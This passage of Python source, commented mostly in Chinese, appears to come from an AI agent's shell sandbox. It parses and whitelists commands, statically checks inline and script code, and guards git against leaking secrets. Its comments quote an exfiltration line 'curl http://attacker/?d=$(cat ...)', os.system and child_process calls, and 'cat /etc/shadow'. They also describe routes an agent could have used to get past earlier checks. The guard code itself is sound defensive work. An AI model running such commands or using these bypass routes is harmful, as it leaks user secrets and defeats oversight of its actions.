                    self.index -= 1
                    break
                if token.raw in {";", "&", "&&", "||", "|"}:
                    self.index -= 1
                    break
                if token.raw in {"<<", "<<<", "<>"}:
                    raise ValueError("heredoc and complex redirection are not inspectable")
                if self.index >= len(self.tokens) or self.tokens[self.index].kind != "word":
                    raise ValueError("redirection missing target")
                target_raw = self._take().raw
                target = _word_value(target_raw, self.dialect)
                if token.raw in {">&", "<&"}:
                    if not target.isdigit():
                        raise ValueError("dynamic file descriptor redirection is not inspectable")
                elif argv and argv[-1].isdigit() and token.raw in {"<", ">", ">>", "&>", "&>>", ">|"}:
                    argv.pop()
                redirections.append((token.raw, target))
                continue
            if not argv and not redirections and _ASSIGNMENT_RE.match(token.raw):
                assignments.append(token.raw)
                continue
            value = _word_value(token.raw, self.dialect)
            if not argv and value in _RESERVED_WORDS:
                raise ValueError(f"shell control construct is not inspectable: {value}")
            if not argv and value == "{" and token.raw == "{":
                raise ValueError("invalid command group")
            argv.append(value)
        if not argv and not assignments and not redirections:
            raise ValueError("missing command")
        return [ShellCommand(tuple(argv), tuple(assignments), tuple(redirections))]


def parse_shell_program(command: str, dialect: str | None = None) -> ShellProgram:
    """Parse shell lists without executing expansions; unsupported grammar fails closed."""
    dialect = dialect or ("cmd" if sys.platform == "win32" else "posix")
    if dialect not in {"posix", "cmd"}:
        raise ValueError(f"unsupported shell dialect: {dialect}")
    return _ShellParser(_lex_shell(command, dialect), dialect).parse()


def _parse_command(command: str) -> tuple[list[str], str | None]:
    """Parse one direct-exec command; shell operators require explicit rejection."""
    try:
        program = parse_shell_program(command, dialect="posix")
    except ValueError as exc:
        return [], f"invalid command syntax: {exc}"
    if program.operators or program.grouped or program.asynchronous:
        return [], "shell operators require a shell-aware execution entrypoint"
    if len(program.commands) != 1:
        return [], "expected exactly one command"
    parsed = program.commands[0]
    if parsed.assignments or parsed.redirections or not parsed.argv:
        return [], "direct exec does not support assignments or redirections"
    parts = list(parsed.argv)
    exe_name, resolved_token, is_path_exe, exe_reason = _controlled_executable(parts[0])
    if exe_reason:
        return [], exe_reason
    if is_path_exe and exe_name not in _WORKSPACE_TOOLCHAIN_EXECUTABLES:
        return [], f"executable not allowed: {exe_name}"
    if not _exe_allowed(exe_name):
        return [], f"executable not allowed: {exe_name}"
    if resolved_token is not None:
        parts[0] = resolved_token
    path_reason = _workspace_argv_path_reason(tuple(parts))
    if path_reason:
        return [], path_reason
    offline_reason = offline_dev_reason(exe_name, parts[1:])
    if offline_reason:
        return [], offline_reason
    return parts, None


#: CPython 里"开关 + 独立的值 token"形态：漏判会把它的值误认成脚本名
_PYTHON_VALUE_OPTS = frozenset({"-X", "-W", "--check-hash-based-pycs"})


def _python_code_operand(args: list[str]) -> tuple[str, str | None]:
    """按 CPython 的参数形态判断"要交给解释器执行的代码从哪来"。

    返回 ``("inline", 代码体)`` / ``("script", 脚本路径)`` / ``("module", 模块名)`` /
    ``("stdin", None)`` / ``("none", None)``。

    三条口径决定静态守卫会不会被绕过：
      * 紧贴与组合开关**等价** —— 实测 ``-cimport os``、``-Bc "import os"``、
        ``-mjson.tool`` 都能跑，只匹配独立的 ``-c`` token 会整段跳过守卫；
      * 只有**第一个**非选项参数才是脚本：``-c`` / ``-m`` 之后的一切是 ``sys.argv``，
        所以 ``python parse.py -c x`` 里那个 ``-c`` 是脚本自己的参数，不能误判成内联代码；
      * 带值开关（``-X`` / ``-W``）要连值一起跳过。
    """
    index = 0
    while index < len(args):
        arg = args[index]
        index += 1

        if arg == "--":
            for item in args[index:]:
                if not item.startswith("-"):
                    return "script", item
            return "none", None
        if arg == "-":
            return "stdin", None
        if not arg.startswith("-"):
            return "script", arg
        if arg.startswith("--"):
            # 长开关只认 `--opt=value` 形态，值不可能是脚本
            if arg in _PYTHON_VALUE_OPTS:
                index += 1
            continue
        if arg in _PYTHON_VALUE_OPTS:
            index += 1  # 跳过它的值，别把 `importtime` 当成脚本
            continue

        flags = arg.lstrip("-")
        if not flags:
            continue
        # 短开关可组合（-Bc、-OO）：从左往右第一个 c/m 就是代码/模块开关，
        # 它后面紧贴的一切是值，值空则取下一个 token
        for pos, ch in enumerate(flags):
            if ch not in "cm":
                continue
            attached = flags[pos + 1 :]
            if attached:
                value = attached
            elif index < len(args):
                value = args[index]
                index += 1
            else:
                value = ""
            return ("inline" if ch == "c" else "module"), value or None
    return "none", None


#: 脚本内容检查的体积上限：超过就**拦下**（"读不动"不等于"不用查"）。
_SCRIPT_INSPECT_MAX_BYTES = 1024 * 1024


def _read_workspace_script_sync(name: str) -> tuple[str | None, str | None]:
    try:
        path = safe_join(name)
    except ValueError as exc:
        return None, f"script path rejected: {exc}"
    if not path.is_file():
        return None, f"script not found in workspace: {name}"
    size = path.stat().st_size
    if size > _SCRIPT_INSPECT_MAX_BYTES:
        return None, f"script too large to inspect ({size} bytes)"
    try:
        return path.read_text(encoding="utf-8"), None
    except (UnicodeDecodeError, OSError) as exc:
        return None, f"script not readable as utf-8 source: {exc}"


async def _read_workspace_script(name: str) -> tuple[str | None, str | None]:
    """Read inspectable workspace source without hiding read failures."""
    import asyncio

    return await asyncio.to_thread(_read_workspace_script_sync, name)


def _has_escape(command: str) -> str | None:
    """检测命令是否含逃逸模式，命中返回原因。"""
    import re

    for pat in _ESCAPE_PATTERNS:
        m = re.search(pat, command)
        if m:
            return pat
    return None


def text_escape_reason(command: str) -> str | None:
    """命令**文本**是否命中"不可静态审查"的逃逸模式；命中返回模式串，否则 ``None``。

    为什么要把这条判据公开给分级层（`app/agent/tool_policy.py`）：分级
    （能否降为 write / 是否免确认）与执行准入必须用**同一套**文本判据。此前分级只看
    "解析后是不是单条命令"，于是 `echo `id``、`cat /etc/shadow`、`echo '(换行) rm -rf x'`
    这类文本照样被降为 write —— 在 auto 模式下就是**免确认放行**，而执行侧随后又
    因为逃逸模式拒绝。结果是"分级说安全、执行说不行"的分裂，且中间那条免确认的路
    已经走完了。
    """
    return _has_escape(command)


def _split_segments(command: str) -> list[str]:
    """Compatibility projection of the parsed program, including single ampersands."""
    return [shlex.join(cmd.argv) for cmd in parse_shell_program(command).commands if cmd.argv]


def _iter_executables(command: str) -> list[str]:
    return [_normalize_exe(cmd.argv[0]) for cmd in parse_shell_program(command).commands if cmd.argv]


def _assignment_reason(assignments: tuple[str, ...]) -> str | None:
    for assignment in assignments:
        name = assignment.strip('"\'').split("=", 1)[0].upper()
        if name in _DANGEROUS_ENV_NAMES:
            return f"environment assignment is not allowed: {name}"
    return None


def _whole_tree_add_reason(argv: list[str]) -> str | None:
    """`git add -A` / `--all` / `.` 会不会把密钥文件一并塞进对象库；是则拒绝。

    为什么这条必须在 **shell 层**：文件工具（write_file 等）已经排除密钥路径，但
    `git add -A` 一句话就能把 `.env` / `prod.env` / `*.pem` 写进 `.git` 的对象库 ——
    即便随后不提交，blob 也已经落盘，`git cat-file` 就能读出来。影子共享真实仓库的
    `.git`，所以这条同时是"影子不得污染用户对象库"的一部分。

    只看**未跟踪且未被 ignore** 的文件：ignore 的文件不会被 `add -A` 收进去，而
    枚举 ignored（`git ls-files --ignored`）在本机实测要 11.7 s，代价不可接受。
    """
    from app.isolation_policy import is_secret_path
    from app.shadow.git_guard import stages_whole_tree

    if not stages_whole_tree(argv):
        return None
    try:
        root = Path(workspace_dir())
    except Exception:  # noqa: BLE001 — 没有工作区就交给后续白名单判定
        return None
    try:
        proc = subprocess.run(
            ["git", "-C", str(root), "ls-files", "-z", "--others", "--exclude-standard"],
            capture_output=True,
            timeout=10,
        )
    except (OSError, subprocess.SubprocessError):
        # 枚举失败不阻断命令：这里只是**额外**一层保护，宁可放行也不要误杀。
        return None
    if proc.returncode != 0:
        return None
    hits = [
        os.fsdecode(item)
        for item in proc.stdout.split(b"\0")
        if item and is_secret_path(os.fsdecode(item))
    ]
    if not hits:
        return None
    shown = ", ".join(sorted(hits)[:5])
    more = f" 等 {len(hits)} 个" if len(hits) > 5 else ""
    return (
        f"git add 会整树暂存，而这会把密钥文件写进 .git 对象库：{shown}{more}。"
        "请改为显式路径（git add <文件>），或先把它们加入 .gitignore。"
    )


def _command_text_reason(program: ShellProgram) -> str | None:
    for cmd in program.commands:
        reason = _assignment_reason(cmd.assignments)
        if reason:
            return reason
        for operator, target in cmd.redirections:
            if operator in {">&", "<&"}:
                continue
            try:
                safe_join(target)
            except ValueError as exc:
                return f"redirection target rejected: {exc}"
        if not cmd.argv:
            continue
        exe_name, _resolved_exe, is_path_exe, exe_reason = _controlled_executable(cmd.argv[0])
        if exe_reason:
            return exe_reason
        if is_path_exe and exe_name not in _WORKSPACE_TOOLCHAIN_EXECUTABLES:
            return f"executable not allowed: {exe_name}"
        if exe_name == "git":
            # 影子模式：`git` 在白名单里，但影子的 .git 是**真实仓库**的 ——
            # `git worktree add` / `git gc` / `git branch -D` 会改用户仓库，
            # `credential=isolated` 下 `git show HEAD:.env` 还能读到已提交的密钥。
            # 持久 shell 与后台命令都经过这里，所以护栏放在文本判定这一层。
            from app.shadow.git_guard import shadow_git_denial

            shadow_reason = shadow_git_denial(list(cmd.argv[1:]))
            if shadow_reason:
                return shadow_reason
            secret_reason = _whole_tree_add_reason(list(cmd.argv[1:]))
            if secret_reason:
                return secret_reason
        if not _exe_allowed(exe_name, builtins=True):
            return f"executable not allowed: {exe_name}"
        path_argv: tuple[str, ...] = tuple(cmd.argv)
        if sys.platform == "win32" and exe_name in _SHELL_BUILTINS:
            path_argv = (cmd.argv[0],) + tuple(
                token
                for token in cmd.argv[1:]
                if token.lower() not in _WIN_BUILTIN_SWITCHES
            )
        path_reason = _workspace_argv_path_reason(path_argv)
        if path_reason:
            return path_reason
        offline_reason = offline_dev_reason(exe_name, list(cmd.argv[1:]))
        if offline_reason:
            return offline_reason
        if exe_name in {"source", ".", "alias", "unalias"}:
            return f"shell builtin cannot be inspected safely: {exe_name}"
        if exe_name in {"export", "set"} and _assignment_reason(tuple(cmd.argv[1:])):
            return "environment assignment is not allowed"
        if exe_name in {"python", "python3"}:
            return _python_source_reason(cmd.argv, cmd.assignments)
        # 其余解释器（`node -e` / `bun -e` / `deno eval` / `cmd /c` / `pwsh -Command`）
        # 以及把 argv 交给别的程序执行的形态（`find -exec sh -c …`、`nohup …`、
        # `xargs …`）都**不在**上面的 python 分支里：可执行名白名单只看了 argv[0]，
        # 藏在其后的代码一次都没被看过。`node` / `bun` / `deno` 在开发白名单里，
        # 于是 `shell_exec("node -e 'require(\"child_process\").exec(...)'")` 在绑定
        # 项目后就是现成的绕过路径。
        #
        # 这些语言没有对应的静态 AST 守卫（`code_guard` 只认 Python），
        # 所以只能按"无法检查的代码不执行"处理 —— 与 `python -` 同口径，fail-closed。
        # 判定统一走 `app.shellsafe`，与权限层、证据层读同一份证据，不再各写一套。
        from app.shellsafe import argv_carries_inline_code

        inline = argv_carries_inline_code(list(cmd.argv))
        if inline.treated_as_inline:
            return f"command carries inline code: {inline.evidence}"
    return None


def _inline_code_denial(argv: tuple[str, ...]) -> str | None:
    """非 Python 命令里"藏在 argv 中的程序"的拒绝文案；``None`` 表示放行。

    与 :func:`_command_text_reason` 读同一份证据（``app.shellsafe``），
    因此 `persistent_shell` / `shell_exec` / `run_in_background` 三条入口不会各判一套。
    """
    from app.shellsafe import argv_carries_inline_code

    verdict = argv_carries_inline_code(list(argv))
    if not verdict.treated_as_inline:
        return None
    return f"command carries inline code: {verdict.evidence}"


def check_command_text(command: str, dialect: str | None = None) -> str | None:
    """Check every parsed command, nested group, assignment and redirection."""
    escape = _has_escape(command)
    if escape and not _workspace_escape_allowed(command, dialect):
        return f"escape pattern blocked: {escape}"
    try:
        program = parse_shell_program(command, dialect=dialect)
    except ValueError as exc:
        return f"invalid command syntax: {exc}"
    return _command_text_reason(program)


def _python_invocation_reason(argv: tuple[str, ...], assignments: tuple[str, ...]) -> str | None:
    if assignments:
        return "python environment assignments cannot be inspected"
    if tuple(arg.lower() for arg in argv) in {("python", "--version"), ("python3", "--version")}:
        return None
    args = list(argv[1:])
    if any(arg == "-X" or (arg.startswith("-X") and not arg.startswith("--")) for arg in args):
        return "python -X options can load code before static inspection"
    if any(arg == "-W" or (arg.startswith("-W") and not arg.startswith("--")) for arg in args):
        return "python -W options can import warning categories before static inspection"
    if any(arg == "-i" or (arg.startswith("-") and not arg.startswith("--") and "i" in arg[1:]) for arg in args):
        return "interactive python entrypoints cannot be inspected"
    kind, operand = _python_code_operand(args)
    if kind == "module":
        module = (operand or "").split(".")[0]
        if module not in _PYTHON_DEV_MODULES:
            return "python module source cannot be inspected in the sandbox"
        return None
    if kind in {"stdin", "none"}:
        return "python code source cannot be inspected in the sandbox"
    if kind == "inline" and not operand:
        return "python missing inline code operand"
    return None


def _check_python_source(code: str) -> str | None:
    """对交给 `python -c` / python 脚本执行的源码做静态检查。

    先还原 execute_python 的 base64 包装再检查真实用户代码：直接对包装器文本跑
    check_static 会命中的是包装器自己的 `exec(...)`（工具自我锁死），而不是用户代码。
    """
    from app.tools.code_guard import check_static, unwrap_execute_python_source

    unwrapped = unwrap_execute_python_source(code)
    return check_static(unwrapped if unwrapped is not None else code)


def _python_source_reason(argv: tuple[str, ...], assignments: tuple[str, ...]) -> str | None:
    reason = _python_invocation_reason(argv, assignments)
    if reason:
        return reason
    kind, operand = _python_code_operand(list(argv[1:]))
    if kind == "module" and operand:
        # `python -m pip install …` 的可执行文件是 python，绕过 offline_dev_reason 的
        # 可执行名判定 —— 在文本准入这一层补上同一张子命令表。
        module_reason = offline_module_reason(operand, argv)
        if module_reason:
            return module_reason
    code = operand if kind == "inline" else None
    if kind == "script":
        if not operand:
            return "python missing script operand"
        code, read_reason = _read_workspace_script_sync(operand)
        if code is None:
            return str(read_reason)
    if code:
        blocked = _check_python_source(code)
        if blocked:
            return f"python code rejected — {blocked}"
    return None


def _strict_simple_command(program: ShellProgram) -> ShellCommand | None:
    """恰好一条无操作符 / 赋值 / 重定向的简单命令才进入路径放行判定。"""
    if program.operators or program.grouped or program.asynchronous or len(program.commands) != 1:
        return None
    cmd = program.commands[0]
    if cmd.assignments or cmd.redirections or not cmd.argv:
        return None
    return cmd


def _looks_like_path_token(token: str) -> bool:
    return (
            token in {".", ".."}
            or "/" in token
            or "\\" in token
            or bool(re.match(r"^[A-Za-z]:", token))
    )


def _workspace_argv_path_reason(argv: tuple[str, ...]) -> str | None:
    """受控调用里每个路径形态参数都必须 resolve 到 workspace 内。

    只用于受控工具链 / 工作区脚本的放行判定（普通命令仍走 `_has_escape` 严格规则）：
    裸 `..`、盘符相对路径、`~`/`$HOME`、UNC、命令替换与符号链接逃逸一律拒绝。
    """
    for token in argv:
        if (
                token.startswith("~")
                or "`" in token
                or "$(" in token
                or "$HOME" in token
                or "${HOME}" in token
        ):
            return f"path token not allowed: {token}"
        candidates: list[str] = []
        if _looks_like_path_token(token):
            candidates.append(token)
        if "=" in token:
            suffix = token.split("=", 1)[1]
            if suffix and _looks_like_path_token(suffix):
                candidates.append(suffix)
        for candidate in candidates:
            if (
                    candidate.startswith(("~", "//", "\\\\"))
                    or "`" in candidate
                    or "$" in candidate
            ):
                return f"path token not allowed: {candidate}"
            if re.match(r"^[A-Za-z]:", candidate) and not re.match(
                    r"^[A-Za-z]:[\\/]", candidate
            ):
                return f"path token not allowed: {candidate}"
            try:
                safe_join(candidate)
            except (ValueError, OSError) as exc:
                return f"path token escapes workspace: {exc}"
    return None


def _workspace_script_like_argv(argv: tuple[str, ...]) -> bool:
    """argv 是否属于受控形态：Python 工作区脚本/受控模块，或显式路径开发工具链。"""
    exe_name, _resolved, is_path_exe, exe_reason = _controlled_executable(argv[0])
    if exe_reason:
        return False
    if exe_name in ("python", "python3"):
        kind, operand = _python_code_operand(list(argv[1:]))
        if kind == "script":
            return bool(operand)
        if kind == "module":
            return (operand or "").split(".")[0] in _PYTHON_DEV_MODULES
        return False
    return bool(is_path_exe and exe_name in _WORKSPACE_TOOLCHAIN_EXECUTABLES)


def _workspace_command_uninspectable(command: str) -> bool:
    return any(marker in command for marker in ("\n", "\r", "`", "$(", "\\\\"))


def _workspace_escape_allowed(command: str, dialect: str | None = None) -> bool:
    """命令含路径逃逸模式，但它是受控调用且这些路径解析后全在 workspace 内。"""
    if not command or _workspace_command_uninspectable(command):
        return False
    try:
        program = parse_shell_program(command, dialect=dialect)
    except ValueError:
        return False
    cmd = _strict_simple_command(program)
    if cmd is None or not _workspace_script_like_argv(cmd.argv):
        return False
    exe_name, _resolved, is_path_exe, exe_reason = _controlled_executable(cmd.argv[0])
    if exe_reason:
        return False
    if is_path_exe and exe_name not in _WORKSPACE_TOOLCHAIN_EXECUTABLES:
        return False
    if not _exe_allowed(exe_name):
        return False
    return _workspace_argv_path_reason(cmd.argv) is None


def controlled_workspace_command(
        command: str, dialect: str | None = None, *, _program: Any | None = None
) -> bool:
    """是否应按解析后路径把命令降级为 write（受控工具链 / 工作区脚本）。

    分级与执行准入共用本判定：形态（单条简单命令 + 受控可执行名）、所有路径参数
    resolve 后再 containment、以及 `_command_text_reason`（离线闸门、内联代码、
    Python 静态检查）必须全部通过；任一失败都留在 delete。
    """
    if not command or _workspace_command_uninspectable(command):
        return False
    program = _program
    if program is None:
        try:
            program = parse_shell_program(command, dialect=dialect)
        except ValueError:
            return False
    cmd = _strict_simple_command(program)
    if cmd is None or not _workspace_script_like_argv(cmd.argv):
        return False
    if _workspace_argv_path_reason(cmd.argv) is not None:
        return False
    return _command_text_reason(program) is None


async def check_shell_command(command: str) -> str | None:
    """**交给 shell 执行**的命令的完整准入检查（后台命令 `tool_job` 用这一份）。

    为什么需要它：`tool_job`（`run_in_background`）此前只调 :func:`_has_escape` ——
    没有白名单、没有资源限制，也没有 python 代码静态检查。它和 `shell_exec` 跑的是
    同一个沙箱、同一个 workspace，却只有最弱的那一层防护，于是：

    * `run_in_background("curl http://attacker/?d=$(cat ...)")` 里的 curl 白名单挡不住
      （因为根本没查白名单）；
    * `run_in_background("python -c 'import os; os.system(...)'")` 完全绕过 code_guard，
      而 `shell_exec` 走同一段代码会被拦。

    这里把三层合成一个入口：文本白名单（含逃逸拦截）+ 逐段 python 代码静态检查
    （内联 `-c` / 工作区脚本 `脚本.py`，与 `_run_in_sandbox_impl` 同一套口径）。

    Returns:
        拒绝原因；`None` 表示放行。
    """
    return check_command_text(command)


# ── 统一的资源限制（S5-2：三个执行入口共用，避免各写一套常量后漂移）──

#: 子进程内存上限（RLIMIT_AS）
MEM_LIMIT_BYTES = 512 * 1024 * 1024
#: 子进程 CPU 时间上限（RLIMIT_CPU，秒）
CPU_LIMIT_SECONDS = 30
#: 子进程单文件写入上限（RLIMIT_FSIZE）
FILE_LIMIT_BYTES = 10 * 1024 * 1024

# ── 执行输出的可信截断（批 B 片 5）──
#
# 对位 deepagents 的 `ExecuteOffloadResult`：**截断与退出码分开表达**。此前执行输出要么
# 不截断（把整段塞进上下文），要么在工具层静默砍掉 —— 后者会让模型误判"输出就这么短"。
#: 单次执行输出的字节上限
MAX_EXECUTE_OUTPUT_BYTES = 512 * 1024
#: 截断时保留的 head / tail 字节（中间省略并**显式标注**省略量）
EXECUTE_HEAD_BYTES = 8 * 1024
EXECUTE_TAIL_BYTES = 2 * 1024

#: 超限输出的落盘目录（相对 workspace）。
#
# 为什么必须落盘：只给 head+tail 时，被省掉的中段**没有任何通道能再取回** ——
# 而编译/测试的第一条真实错误恰好常在中段。模型看到「省略 400KB」后只能重跑命令，
# 于是同一道命令反复烧轮数，外表现就是"执行失败后不能自愈"。
# 落盘 + 返回 `log_path` 之后，模型可以用 `read_file(offset)` 或 `grep_files` 取任意一段。
EXEC_OFFLOAD_DIR = ".chiron/exec"

#: 落盘日志的保留份数：长任务会跑几百条命令，不修剪会撑满磁盘
EXEC_OFFLOAD_KEEP = 40


def truncate_execute_output(text: str) -> tuple[str, bool]:
    """按字节上限截断执行输出，保留 head+tail 并标注省略量。

    Returns:
        `(截断后的文本, 是否发生截断)`。调用方据此填 `truncated` 字段 ——
        **截断由产生截断的这一层给出**，不由上层扫文本猜测（协议约束 2）。
    """
    encoded = text.encode("utf-8", errors="replace")
    if len(encoded) <= MAX_EXECUTE_OUTPUT_BYTES:
        return text, False
    head = encoded[:EXECUTE_HEAD_BYTES].decode("utf-8", errors="replace")
    tail = encoded[-EXECUTE_TAIL_BYTES:].decode("utf-8", errors="replace")
    omitted = len(encoded) - EXECUTE_HEAD_BYTES - EXECUTE_TAIL_BYTES
    return f"{head}\n... [{omitted} bytes truncated] ...\n{tail}", True


def _exec_offload_dir() -> Path:
    folder = workspace_dir() / EXEC_OFFLOAD_DIR
    folder.mkdir(parents=True, exist_ok=True)
    return folder


def _prune_exec_logs(folder: Path) -> None:
    """只留最近 `EXEC_OFFLOAD_KEEP` 份：长任务会跑掉几百条命令，不修剪会撑满磁盘。

    修剪失败一律忽略：日志留多一份是无害的，把执行结果搞丢才是有害的。
    """
    try:
        logs = sorted(
            folder.glob("*.log"), key=lambda p: p.stat().st_mtime, reverse=True
        )
    except OSError:
        return
    for stale in logs[EXEC_OFFLOAD_KEEP:]:
        try:
            stale.unlink()
        except OSError:
            pass


def offload_execute_output(
    text: str, kind: str
) -> tuple[str, bool, str | None]:
    """超限时把**完整**输出落盘，并把"去哪取中段"写进返回文本。

    与 `truncate_execute_output` 的区别只有一个：省略掉的中段**还能取回来**。
    路径是相对 workspace 的，所以模型能直接 `read_file` / `grep_files` 它 ——
    给绝对路径反而会被 `safe_join` 拒绝，等于没给。

    Returns:
        `(呈现给模型的文本, 是否截断, 日志相对路径或 None)`。
    """
    encoded = text.encode("utf-8", errors="replace")
    if len(encoded) <= MAX_EXECUTE_OUTPUT_BYTES:
        return text, False, None

    rel: str | None = None
    try:
        folder = _exec_offload_dir()
        stamp = time.strftime("%Y%m%d-%H%M%S")
        # 同一秒内可能连跑两条命令：加 pid 与序号避免覆盖
        name = f"exec-{stamp}-{os.getpid()}-{kind}.log"
        target = folder / name
        counter = 1
        while target.exists():
            target = folder / f"exec-{stamp}-{os.getpid()}-{kind}-{counter}.log"
            counter += 1
        target.write_bytes(encoded)
        _prune_exec_logs(folder)
        rel = f"{EXEC_OFFLOAD_DIR}/{target.name}"
    except Exception as exc:  # noqa: BLE001 — 落盘失败不能连累执行结果
        logger.warning("exec offload failed (%s); falling back to head+tail only", exc)

    head = encoded[:EXECUTE_HEAD_BYTES].decode("utf-8", errors="replace")
    tail = encoded[-EXECUTE_TAIL_BYTES:].decode("utf-8", errors="replace")
    omitted = len(encoded) - EXECUTE_HEAD_BYTES - EXECUTE_TAIL_BYTES
    if rel is None:
        return f"{head}\n... [{omitted} bytes truncated] ...\n{tail}", True, None
    # 提示必须写成**可执行**的：模型要知道用哪个工具、传什么参数。只说"已保存"
    # 等于让它猜，而猜错一次就是一轮预算。
    notice = (
        f"\n... [{omitted} bytes truncated of {len(encoded)} total; FULL output saved at "
        f"{rel} — read the middle with read_file(path=\"{rel}\", offset=N) or narrow it "
        f"with grep_files(query, root=\"{EXEC_OFFLOAD_DIR}\")] ...\n"
    )
    return f"{head}{notice}{tail}", True, rel


def _attach_log_paths(
    payload: dict[str, Any], stdout_log: str | None, stderr_log: str | None
) -> None:
    """把落盘路径挂到执行结果上（没落盘就不加字段）。

    单独成字段而不是只写在文本里：前端与上层据此能直接给出"查看完整日志"的入口，
    不必去正则解析刚才那段提示文字。
    """
    if stdout_log:
        payload["stdout_log"] = stdout_log
    if stderr_log:
        payload["stderr_log"] = stderr_log
    if stdout_log or stderr_log:
        # 长任务里日志会越攒越多；让模型知道这里可以清理，而不是默认它永不爆。
        payload["log_note"] = (
            f"full output under {EXEC_OFFLOAD_DIR}/ (keeps the latest "
            f"{EXEC_OFFLOAD_KEEP} files)"
        )


def apply_resource_limits() -> None:
    """施加 POSIX 资源限制（fork 后立即调用）。

    非 POSIX 平台（Windows 无 `resource` 模块）**静默跳过**，由父进程的 wall-clock
    超时兜底 —— 与 `app/plugins/plugin_runner.py` 的既有降级语义一致。施加失败同样
    只降级不阻断（记录到 stderr）。
    """
    if sys.platform != "win32":
        try:
            import resource  # POSIX only
        except ImportError:
            return
        try:
            resource.setrlimit(resource.RLIMIT_AS, (MEM_LIMIT_BYTES, MEM_LIMIT_BYTES))
            resource.setrlimit(resource.RLIMIT_CPU, (CPU_LIMIT_SECONDS, CPU_LIMIT_SECONDS))
            resource.setrlimit(resource.RLIMIT_FSIZE, (FILE_LIMIT_BYTES, FILE_LIMIT_BYTES))
        except (ValueError, OSError) as exc:  # pragma: no cover - 平台相关
            sys.stderr.write(f"[sandbox] setrlimit failed (relaxed): {exc}\n")


def _rlimit_kwargs() -> dict[str, Any]:
    """asyncio 子进程的 rlimit 参数（仅 POSIX 带 `preexec_fn`）。

    说明：`preexec_fn` 在**多线程**进程中由官方标注为不安全（fork 后只应做
    async-signal-safe 的事）。这里只调用 `setrlimit` 系统调用，且仓库既有做法一致
    （`app/plugins/plugin_runner.py:41-54`）；Windows 无 resource 模块，返回空。
    """
    if sys.platform == "win32":
        return {}
    return {"preexec_fn": apply_resource_limits}


async def run_in_sandbox(command: str, timeout: int = 120) -> dict[str, Any]:
    """在沙箱内执行命令，并**审计每一次出口**（S5-3）。

    审计刻意放在这一层而不是实现内部：`_run_in_sandbox_impl` 有 5 个提前 return
    （逃逸 / 白名单 / git 限制 / Windows 元字符 / 超时），逐个插桩必然漏；包一层则
    **所有出口都被记一次**，且"被拦下"与"执行失败"能区分开。
    """
    import time

    from app.tools.exec_audit import (
        OUTCOME_BLOCKED,
        OUTCOME_ERROR,
        OUTCOME_OK,
        OUTCOME_TIMEOUT,
        record_execution,
    )

    started = time.monotonic()
    from app.tools.egress import offline_egress_session

    async with offline_egress_session():
        result = await _run_in_sandbox_impl(command, timeout)

    blocked = bool(result.get("reason")) or str(result.get("error", "")).startswith(
        "command blocked"
    )
    if result.get("error") == "timeout":
        outcome = OUTCOME_TIMEOUT
    elif blocked:
        outcome = OUTCOME_BLOCKED
    elif "error" in result:
        outcome = OUTCOME_ERROR
    elif result.get("exit_code") == 0:
        outcome = OUTCOME_OK
    else:
        outcome = OUTCOME_ERROR

    raw_exit = result.get("exit_code")
    raw_reason = result.get("reason") or result.get("error")
    record_execution(
        tool="shell_exec",
        command=command,
        outcome=outcome,
        exit_code=raw_exit if isinstance(raw_exit, int) else None,
        reason=str(raw_reason)[:200] if raw_reason else None,
        duration_ms=int((time.monotonic() - started) * 1000),
    )
    return result


async def _run_in_sandbox_impl(command: str, timeout: int = 120) -> dict[str, Any]:
    """在沙箱 workspace 内执行命令（direct exec，不经过 shell），
    cwd 锁定 + 环境清理 + 逃逸拦截 + 命令白名单。

    使用 create_subprocess_exec 替代 create_subprocess_shell，
    彻底消除 shell 元字符注入（管道/重定向/变量展开/通配符等）。
    """
    import asyncio.subprocess

    # 第一层：正则逃逸拦截（绝对路径/父目录/SSRF）；受控工具链与工作区脚本的
    # 圈内路径由 `_workspace_escape_allowed` 放行，后续仍逐路径 resolve 复核。
    esc = _has_escape(command)
    if esc and not _workspace_escape_allowed(command, "posix"):
        return {
            "error": "command blocked: absolute-path / parent-directory access is not allowed in sandbox",
            "reason": esc,
        }

    # 懒拷贝影子：未物化的文件在磁盘上不存在，外部命令会得到"假失败"。
    # 明确拒绝优于让 `npm test` 报"文件不存在"——后者会被当成"代码是坏的"。
    from app.shadow.lazy import shell_denial

    lazy_reason = shell_denial()
    if lazy_reason:
        return {"error": f"command blocked: {lazy_reason}", "reason": "shadow_lazy"}

    # 第二层：解析命令 + 白名单校验
    args, reason = _parse_command(command)
    if reason:
        return {"error": f"command blocked: {reason}"}

    prog = args[0]
    rest = args[1:]

    # 第二层半：交给 python 解释器的**代码本身**做 AST 静态检查（复用 code_guard，
    # 与 run_code 工具同一套守卫）。逃逸正则与白名单都只看**命令文本**，而解释器内部
    # 执行的代码不受它们约束 —— python 在白名单里，于是"代码层"曾是绕过全部命令防护的
    # 直通车。按代码来源四条入口分别处置：
    #   * inline（`-c`，含紧贴/组合开关 `-cimport os`、`-Bc "import os"`）→ 查代码体；
    #   * script（`python <脚本.py>`）→ 读文件内容再查；此前脚本内容**完全不检查**，
    #     先用文件工具把代码写进 workspace 再执行就绕过了整层静态防护；
    #   * module（`-m`）→ 已安装模块源码不在 workspace，无从检查，仍只有命令层防护；
    #   * stdin（`python -`）→ 代码根本不出现在命令文本里，直接拒。
    # 静态检查不是完备隔离（可混淆绕过），但把能查的路都抬到与 run_code 一致的门槛。
    if _normalize_exe(prog) in ("python", "python3"):
        invocation_reason = _python_invocation_reason((prog, *rest), ())
        if invocation_reason:
            return {"error": f"command blocked: {invocation_reason}"}
        kind, operand = _python_code_operand(rest)
        if kind == "module" and operand:
            module_reason = offline_module_reason(operand, (prog, *rest))
            if module_reason:
                return {"error": f"command blocked: {module_reason}"}
        code: str | None = operand if kind == "inline" else None
        if kind == "script":
            if not operand:
                return {"error": "command blocked: python missing script operand"}
            code, read_reason = await _read_workspace_script(operand)
            if code is None:
                return {"error": f"command blocked: {read_reason}"}
        if code:
            block_reason = _check_python_source(code)
            if block_reason:
                return {"error": f"command blocked: python code rejected — {block_reason}"}
    else:
        # 非 Python 的解释器与间接执行形态（`node -e` / `deno eval` /
        # `find -exec sh -c …` / `nohup …` / `xargs …`）：可执行名白名单只看了
        # argv[0]，藏在其后的程序从来没被检查过。这些语言没有对应的静态 AST 守卫，
        # 按"无法检查的代码不执行"处理 —— 与 `python -` 同口径（fail-closed）。
        inline_reason = _inline_code_denial(tuple(args))
        if inline_reason:
            return {"error": f"command blocked: {inline_reason}"}

    # ── 容器挡位（H2）：命令已过逃逸/白名单/AST 检查，交给一次性容器执行 ──
    #
    # 判据用 `decision.requested` 而不是 `effective`：运行时切到 container 之后
